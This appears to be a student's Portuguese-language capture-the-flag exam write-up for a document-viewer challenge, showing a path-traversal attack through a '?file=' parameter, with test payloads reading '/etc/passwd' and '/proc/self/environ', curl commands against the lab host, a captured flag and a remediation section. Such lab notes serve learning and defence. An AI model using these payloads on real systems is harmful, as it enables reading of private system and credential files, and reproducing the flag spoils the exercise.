# mt9 — Dinastia Document Viewer: `?file=` com caminho absoluto → `/flag/flag`

> Resolvido pelo colega em ~5 min. O chall mais fácil do exame: devia ser o primeiro a fazer.

| | |
|---|---|
| Tipo | lfi / traversal |
| Alvo | `http://mt9.chal.deti:8088` |
| CWEs dados | CWE-22 (Path Traversal), CWE-73 (External Control of File Name) |
| Dificuldade | easy-medium (2 solves) |
| Flag | `flag{e5e9bfeef8daeb9f8aa971d38d1fd183}` (do colega; as flags são por aluno) |

## TL;DR (para o exame)

Os documentos abrem com `/view?file=<nome>`. O valor vai direto para `open()`:
`/view?file=/flag/flag` → flag.

## Como reconhecer

- "Documents are opened by name" + `?file=` no URL.
- CWE-73 = o utilizador controla o **nome do ficheiro**; CWE-22 = consegue sair da pasta.

## Como confirmar (é vulnerável?)

| Envia | Vês | Conclusão |
|---|---|---|
| `?file=<um documento real>` | o documento | baseline |
| `?file=nao-existe.txt` | erro (às vezes com o caminho completo: pasta base!) | é um caminho de ficheiro |
| `?file=./<documento real>` | o mesmo documento | o valor vai direto ao sistema de ficheiros |
| `?file=/etc/passwd` | `root:x:0:0:` | caminhos absolutos aceites → confirmado |
| `?file=../../../../etc/passwd` | `root:x:0:0:` | traversal relativo também |

## Passo a passo

1. Abrir um documento e ver o URL: `/view?file=<nome>`.
2. `?file=/etc/passwd` → confirma.
3. `?file=/flag/flag` → flag. (Se não: `/flag`, `/flag.txt`, `/proc/self/environ`,
   `/proc/self/cwd/app.py` para ver o código e onde está a flag.)

## Payload / exploit final

```bash
curl -s "http://mt9.chal.deti:8088/view?file=/flag/flag" | grep -o 'flag{[^}]*}'
curl -s "http://mt9.chal.deti:8088/view?file=../../../../flag/flag" | grep -o 'flag{[^}]*}'   # se absolutos forem bloqueados
```

## Porque funciona

A app junta o nome à pasta de documentos (`os.path.join(DOCS, file)`) sem verificar o resultado;
com um caminho absoluto o `join` descarta a pasta base, e com `../` sai-se dela.

## Correção

Allowlist de documentos; `os.path.basename()`; ou `realpath` + verificar que fica dentro da pasta
base; a app não deve ter permissão de leitura em `/flag`.

## Becos sem saída / notas

- Nenhum: é rápido. Lição do exame: **fazer primeiro os challs rápidos** (este levou 5 min e foi a
  única flag do colega).

## Segundo write-up (outro colega, não testou)

Log cru com a página inicial: [evidence/logs/mt9-document-viewer.md](../evidence/logs/mt9-document-viewer.md).
Documentos listados (para o baseline do passo 1):
`memos/2026-10-holiday-rota.txt`, `memos/2026-11-viewer-migration.txt` (ler: pode explicar a pasta
base / o que mudou na migração), `policies/acceptable-use.txt`, `policies/records-retention.txt`,
`policies/visitor-access.txt`, `reports/q1-logistics-summary.txt`, `reports/q2-logistics-summary.txt`,
`reports/q3-fleet-maintenance.txt`, `reports/warehouse-utilisation.csv`.
Reconheceu CWE-22/73 logo pelo `?file=` mas passou à frente sem testar — o chall de 5 minutos que
deu a flag ao primeiro colega.

## Notas relacionadas

- [lfi-path-traversal](../../../05-injection/lfi-path-traversal.md) (§0 confirmar)
